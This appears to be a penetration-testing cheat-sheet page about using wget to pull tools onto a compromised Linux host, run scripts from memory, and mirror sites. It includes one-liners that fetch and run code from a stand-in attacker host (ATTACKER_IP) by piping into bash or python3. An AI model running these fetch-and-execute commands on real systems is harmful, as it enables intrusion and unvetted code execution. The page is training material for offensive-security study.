---
tool: wget
slug: wget
stages: [misc]
group: file-transfer
order: 70
targets: [linux]
category: Downloading and mirroring over HTTP/FTP
platforms: [linux]
services: [http, https, ftp]
ports: [80, 443, 21, 8000]
tags: [wget, download, mirror, recursive, file-transfer]
attack: [T1105]
summary: The no-fuss downloader. Pull a tool onto a foothold, stream a script straight into an interpreter, resume a broken transfer, or mirror a whole site for offline review. Built for non-interactive shells, where it just works without flags.
references:
  - GNU Wget manual | https://www.gnu.org/software/wget/manual/wget.html
  - HackTricks: exfiltration | https://book.hacktricks.wiki/en/generic-methodologies-and-resources/exfiltration.html
---

## When to reach for it

You need a file on the box and the box has `wget`: fetching [PEASS](/cpts/#tool-peass), a static binary or an exploit from your HTTP server, or grabbing a site's contents to read offline. It is the download half of [curl](/cpts/#tool-curl) with saner defaults for scripting — no flags needed to write the file to disk.

## Key flags

- `-O file` / `-O-`: save under a chosen name, or stream to stdout (`-O-`).
- `-q` / `-qO-`: quiet; `-qO-` streams silently into a pipe.
- `-c`: continue (resume) a partial download.
- `-P dir`: save into a directory prefix.
- `-i list.txt`: fetch every URL in a file.
- `--header 'Name: value'`, `--user=` / `--password=`: headers and auth.
- `--post-data 'a=1'`: send a POST body.
- `--no-check-certificate`: ignore TLS cert errors (self-signed labs).
- `-r -np -l N`: recursive, no parent directories, depth N; `-m`: mirror (recursive + timestamps + infinite depth).
- `-A`/`-R`: accept/reject by extension when recursing (e.g. `-A pdf,txt`).

## Commands

Download a tool, or run one straight from memory without touching disk:

```bash
wget http://ATTACKER_IP:8000/linpeas.sh -O /tmp/lp.sh
wget -qO- http://ATTACKER_IP:8000/linpeas.sh | bash          # fileless
wget -qO- http://ATTACKER_IP:8000/x.py | python3
```

Resume a broken transfer and fetch a batch of URLs:

```bash
wget -c http://ATTACKER_IP:8000/big.bin -O /tmp/big.bin
wget -i urls.txt -P /tmp/loot
```

Grab a page over a self-signed cert, or send a quick POST:

```bash
wget --no-check-certificate https://HOST/config -O config.html
wget --post-data 'user=admin&pass=admin' http://HOST/login -O -
```

Mirror a directory or site for offline review:

```bash
wget -r -np -l 2 http://HOST/docs/ -P ./docs            # recurse, stay under /docs
wget -m -A pdf,txt http://HOST/files/                    # mirror, keep only pdf/txt
```

## Workflow

1. Confirm `wget` exists (`command -v wget`); if only `curl` is present, switch to [curl](/cpts/#tool-curl).
2. Host the file on your box (`python3 -m http.server 8000`) — see [File transfer](/cpts/#tool-file-transfer).
3. Pull with `-O /tmp/name`, or `-qO- | bash` when you want it in memory and nothing on disk.
4. For a site, start with `-r -np -l 1` and raise the depth only if needed, to avoid dragging down a huge tree.
5. Verify the file (`md5sum`) before you run it, especially after a resumed or recursive pull.

## Notes

`wget` ships on most Linux hosts but not on stock Windows (there `curl.exe`, `certutil` or PowerShell do the job — see [File transfer](/cpts/#tool-file-transfer)). `-qO- | bash` is the fastest way to run a remote script, but it runs code you have not read — fetch to a file and check it first unless the source is yours. Recursive and mirror pulls can be heavy and noisy; cap the depth (`-l`) and narrow with `-A`/`-R` so you take only what you need. `--no-check-certificate` drops transport trust, so keep it to lab targets.
